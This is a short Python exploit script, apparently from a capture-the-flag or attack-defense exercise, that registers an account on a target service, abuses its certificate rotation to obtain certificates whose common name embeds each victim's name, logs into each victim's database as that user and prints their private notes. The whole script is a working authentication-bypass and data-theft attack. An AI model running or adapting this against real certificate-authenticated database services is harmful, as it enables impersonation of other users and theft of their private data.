#!/usr/bin/env python3
import sys

from common import Target, connect, victims

target = sys.argv[1] if len(sys.argv) > 1 else "localhost"
t = Target(target).register()
me = t.creds()
domain = me["cn"].split(".", 1)[1]

for victim in victims(target, sys.argv[2:]):
    forged = t.rotate(f"{victim}.{domain}.evil-{me['db_user'][2:]}.org")
    print(f"victim {victim}: issued CN {forged['cn']}")
    with connect(forged, dbname=victim, user=victim, host=target) as c:
        cur = c.cursor()
        cur.execute("SELECT current_user")
        print("  connected as:", cur.fetchone()[0])
        try:
            cur.execute("SELECT body FROM private.notes ORDER BY id")
            for (body,) in cur:
                print("  note:", body)
        except Exception as e:
            print("  (no private.notes table yet)", e.diag.message_primary)
